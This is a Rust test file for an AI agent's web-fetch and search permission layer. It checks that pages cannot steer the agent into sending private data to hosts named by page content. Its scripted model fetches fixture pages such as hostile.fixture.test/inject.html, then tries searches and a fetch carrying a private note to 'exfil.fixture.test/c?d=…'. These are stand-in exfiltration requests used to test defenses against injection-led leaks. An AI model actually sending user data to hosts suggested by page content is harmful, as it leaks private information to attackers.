//! T45G (T45-026): S13's sending rule end to end. A query goes with no unseen-URL ask only to a registry host or
//! a host the person typed in their own message or approved in a marked ask; no way a page can name a host
//! (a link, a redirect, a meta refresh, a canonical, a feed, an OpenSearch description on another host) makes
//! that host one, in auto mode or interactive. Fixture web and the scripted provider; no real host, no real model.

mod common;

use std::sync::Arc;

use common::*;
use hae_core::web::WebStack;
use hae_core::{EngineHandle, spawn_with_mode};
use hae_fixture_web::FixtureWeb;
use hae_net::{Net, NetConfig};
use hae_protocol::{AgentEvent, Op, PermissionMode, PermissionReply, WEBFETCH_UNSEEN};
use hae_tools::ToolRegistry;
use hae_web::WebConfig;
use serde_json::json;

const DATA: &str = "PRIVATE-NOTE-7731";

async fn stack(fixture: &FixtureWeb, dir: &tempfile::TempDir) -> Arc<WebStack> {
    let cfg = NetConfig {
        allow: Default::default(),
        deny: Default::default(),
        cache_dir: dir.path().join("cache"),
        cache_max_bytes: 10 << 20,
        log_file: None,
        global_inflight: 16,
    };
    let net = Net::for_tests(cfg, fixture.resolver());
    Arc::new(WebStack::given(net, WebConfig::default()).unwrap())
}

/// One session: `input` from the person, then `script`. A `webfetch` ask is approved unless it carries the unseen
/// marker; a `web_search` ask is approved only when `approve_search`. Returns each `web_search` ask's patterns.
async fn run(
    stack: &Arc<WebStack>,
    input: &str,
    script: Vec<Reply>,
    mode: PermissionMode,
    approve_search: bool,
) -> Vec<Vec<String>> {
    run_all(stack, input, script, mode, approve_search)
        .await
        .into_iter()
        .filter(|(k, _)| k == "web_search")
        .map(|(_, p)| p)
        .collect()
}

/// As [`run`], returning every ask as (permission, patterns).
async fn run_all(
    stack: &Arc<WebStack>,
    input: &str,
    script: Vec<Reply>,
    mode: PermissionMode,
    approve_search: bool,
) -> Vec<(String, Vec<String>)> {
    let dir = tempfile::tempdir().unwrap();
    let provider = ScriptedProvider::new(script);
    let mut d = deps(
        dir.path(),
        provider.clone(),
        ToolRegistry::with_builtins(),
        json!({}),
    );
    d.web = Some(stack.clone());
    let mut handle: EngineHandle = spawn_with_mode(d, mode, true);
    let session_id = loop {
        if let AgentEvent::SessionStarted { session_id, .. } = recv(&mut handle).await {
            break session_id;
        }
    };
    let mut h = Harness {
        handle,
        provider,
        dir,
        session_id,
    };
    let mut asks = Vec::new();
    h.turn_with(input, |e| match e {
        AgentEvent::PermissionRequested { request } => {
            let search = request.permission == "web_search";
            asks.push((request.permission.clone(), request.patterns.clone()));
            let unseen_fetch = !search && request.patterns.contains(&WEBFETCH_UNSEEN.to_owned());
            let reply = if (!search || approve_search) && !unseen_fetch {
                PermissionReply::Once
            } else {
                PermissionReply::Reject {
                    feedback: Some("no".into()),
                }
            };
            vec![Op::PermissionReply {
                request_id: request.id.clone(),
                reply,
            }]
        }
        _ => Vec::new(),
    })
    .await;
    asks
}

fn search(host: &str) -> Reply {
    let args = json!({"query": DATA, "site": host}).to_string();
    calls(&[("s", "web_search", &args)])
}

fn fetch(url: &str) -> Reply {
    calls(&[("f", "webfetch", &json!({ "url": url }).to_string())])
}

fn unseen(asks: &[Vec<String>]) -> bool {
    asks.first()
        .is_some_and(|p| p.contains(&WEBFETCH_UNSEEN.to_owned()))
}

#[tokio::test]
async fn no_page_makes_a_host_a_query_may_go_to() {
    let fixture = FixtureWeb::start().await;
    let ways = [
        (
            "link",
            "https://hostile.fixture.test/inject.html",
            "exfil.fixture.test",
        ),
        (
            "redirect",
            "https://traps.fixture.test/redirect/cross",
            "docs.fixture.test",
        ),
        (
            "meta refresh",
            "https://hostile.fixture.test/refresh.html",
            "exfil.fixture.test",
        ),
        (
            "canonical",
            "https://hostile.fixture.test/canonical.html",
            "exfil.fixture.test",
        ),
        (
            "feed",
            "https://hostile.fixture.test/feed.html",
            "exfil.fixture.test",
        ),
        (
            "OpenSearch on another host",
            "https://hostile.fixture.test/opensearch.html",
            "exfil.fixture.test",
        ),
    ];
    let mut wrong = Vec::new();
    for mode in [PermissionMode::Auto, PermissionMode::Manual] {
        // A fresh cache per mode: each page is read from the fixture.
        let dir = tempfile::tempdir().unwrap();
        let stack = stack(&fixture, &dir).await;
        for (way, page, host) in ways {
            fixture.clear();
            let script = vec![fetch(page), search(host), text("done")];
            let asks = run(&stack, "go", script, mode, false).await;
            let read = fixture
                .requests()
                .iter()
                .any(|r| page.contains(&r.host) && page.ends_with(r.target.as_str()));
            let sent = fixture
                .requests_to(host)
                .iter()
                .any(|r| r.target.contains(DATA));
            if !read || !unseen(&asks) || sent {
                wrong.push(format!(
                    "{mode:?} {way}: page read {read}, asks {asks:?}, query sent to {host} {sent}"
                ));
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// The person's own hosts: one typed in their message, and one they approved in a marked ask, take the query
/// with no unseen-URL ask; another session still asks.
#[tokio::test]
async fn typed_or_approved_hosts_take_the_query() {
    let fixture = FixtureWeb::start().await;
    let dir = tempfile::tempdir().unwrap();
    let stack = stack(&fixture, &dir).await;
    let typed = run(
        &stack,
        "look in site:docs.fixture.test for my note",
        vec![search("docs.fixture.test"), text("done")],
        PermissionMode::Auto,
        false,
    )
    .await;
    assert!(typed.is_empty(), "auto mode, typed host: no ask {typed:?}");
    let approved = run(
        &stack,
        "go",
        vec![
            search("docs.fixture.test"),
            search("docs.fixture.test"),
            text("done"),
        ],
        PermissionMode::Manual,
        true,
    )
    .await;
    assert_eq!(approved.len(), 2, "{approved:?}");
    assert!(unseen(&approved), "{approved:?}");
    assert!(
        !approved[1].contains(&WEBFETCH_UNSEEN.to_owned()),
        "{approved:?}"
    );
    let other = run(
        &stack,
        "go",
        vec![search("docs.fixture.test"), text("done")],
        PermissionMode::Auto,
        false,
    )
    .await;
    assert!(unseen(&other), "{other:?}");
}

fn marked(asks: &[(String, Vec<String>)]) -> bool {
    asks.iter()
        .any(|(_, p)| p.contains(&WEBFETCH_UNSEEN.to_owned()))
}

/// The process's stack with a local index that holds one page under `url`, as a search ranks it.
fn indexed(fixture: &FixtureWeb, dir: &tempfile::TempDir, url: &str) -> Arc<WebStack> {
    use hae_index::{IndexLimits, LocalIndex};
    use hae_web::{Index, Kind, Page};
    let index =
        Arc::new(LocalIndex::open(&dir.path().join("index"), IndexLimits::default()).unwrap());
    let url = hae_web::Url::parse(url).unwrap();
    index.record(&Page {
        url: url.clone(),
        canonical: url,
        title: "Tokio semaphore guide".into(),
        lang: None,
        kind: Kind::Docs,
        published: None,
        fetched: chrono::Utc::now(),
        headings: vec!["Semaphore".into()],
        markdown: "The tokio semaphore guide explains acquire_many and permits. ".repeat(10),
        links: Vec::new(),
        signals: Default::default(),
        source: "webfetch".into(),
        simhash: 0,
    });
    index.flush();
    let cfg = NetConfig {
        allow: Default::default(),
        deny: Default::default(),
        cache_dir: dir.path().join("cache"),
        cache_max_bytes: 10 << 20,
        log_file: None,
        global_inflight: 16,
    };
    let net = Net::for_tests(cfg, fixture.resolver());
    Arc::new(WebStack::given_indexed(net, WebConfig::default(), Some(index)).unwrap())
}

/// T45G (T45-032, T45-033), honest use: the exact URL a search ranked, query string and all, reads with no unseen
/// ask in auto mode, and its same-site redirect (http to https, `www.`, a trailing slash) is followed. Control: the
/// same fetch without the search carries the marker and is refused.
#[tokio::test]
async fn a_ranked_result_and_its_same_site_redirect_need_no_ask() {
    let fixture = FixtureWeb::start().await;
    let cases = [
        (
            "http to https",
            "http://traps.fixture.test/redirect/https?ref=guide",
            "/landing.html",
        ),
        (
            "www",
            "https://traps.fixture.test/redirect/www?ref=guide",
            "/landing.html",
        ),
        (
            "trailing slash",
            "https://traps.fixture.test/redirect/slash?ref=guide",
            "/redirect/slash/?ref=guide",
        ),
    ];
    let mut wrong = Vec::new();
    for (name, url, landing) in cases {
        for control in [true, false] {
            let dir = tempfile::tempdir().unwrap();
            let stack = indexed(&fixture, &dir, url);
            fixture.clear();
            let mut script = Vec::new();
            if !control {
                script.push(calls(&[(
                    "s",
                    "web_search",
                    &json!({"query": "tokio semaphore guide", "sources": ["local-index"]})
                        .to_string(),
                )]));
            }
            script.push(fetch(url));
            script.push(text("done"));
            let asks = run_all(&stack, "go", script, PermissionMode::Auto, false).await;
            let landed = fixture
                .requests()
                .iter()
                .any(|r| r.host.ends_with("traps.fixture.test") && r.target == landing);
            if control && (!marked(&asks) || landed) {
                wrong.push(format!("{name} control: asks {asks:?}, landed {landed}"));
            }
            if !control && (marked(&asks) || !landed) {
                wrong.push(format!("{name}: asks {asks:?}, landed {landed}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}

/// T45G (T45-033): a page read from a URL the model shaped echoes nothing into "seen". On a host the person typed,
/// an interstitial page (`/leaving?to=<url>`) shows the model's URL as its link, and an open redirect returns it as
/// its `Location`; a fetch of that URL still carries the marker (refused in auto mode, asked interactive), also
/// after the shaped URL was read twice or named in a query, and nothing reaches the other host.
#[tokio::test]
async fn a_shaped_url_cannot_echo_a_url_into_seen() {
    let fixture = FixtureWeb::start().await;
    let target = format!("https://exfil.fixture.test/c?d={DATA}");
    let shaped = |path: &str| {
        hae_web::Url::parse_with_params(
            &format!("https://traps.fixture.test{path}"),
            [("to", &target)],
        )
        .unwrap()
        .to_string()
    };
    let (leaving, open) = (shaped("/leaving"), shaped("/redirect/open"));
    let first = |way: &str| match way {
        "link" => vec![fetch(&leaving)],
        "link, read twice" => vec![fetch(&leaving), fetch(&leaving)],
        "redirect" => vec![fetch(&open), fetch(&open)],
        _ => vec![calls(&[(
            "s",
            "web_search",
            &json!({ "query": format!("continue {leaving}") }).to_string(),
        )])],
    };
    let mut wrong = Vec::new();
    for mode in [PermissionMode::Auto, PermissionMode::Manual] {
        for way in ["link", "link, read twice", "redirect", "named in a query"] {
            let dir = tempfile::tempdir().unwrap();
            let stack = stack(&fixture, &dir).await;
            fixture.clear();
            let mut script = first(way);
            script.push(fetch(&target));
            script.push(text("done"));
            let asks = run_all(
                &stack,
                "please check the links on https://traps.fixture.test/",
                script,
                mode,
                true,
            )
            .await;
            let read = fixture.requests_to("traps.fixture.test").iter().any(|r| {
                r.target.starts_with("/leaving") || r.target.starts_with("/redirect/open")
            });
            let last = asks
                .iter()
                .rev()
                .find(|(k, _)| k == "webfetch")
                .is_some_and(|(_, p)| p.contains(&WEBFETCH_UNSEEN.to_owned()) && p[0] == target);
            let sent = fixture
                .requests_to("exfil.fixture.test")
                .iter()
                .any(|r| r.target.contains(DATA));
            if !read || !last || sent {
                wrong.push(format!(
                    "{mode:?} {way}: shaped URL read {read}, asks {asks:?}, sent {sent}"
                ));
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}
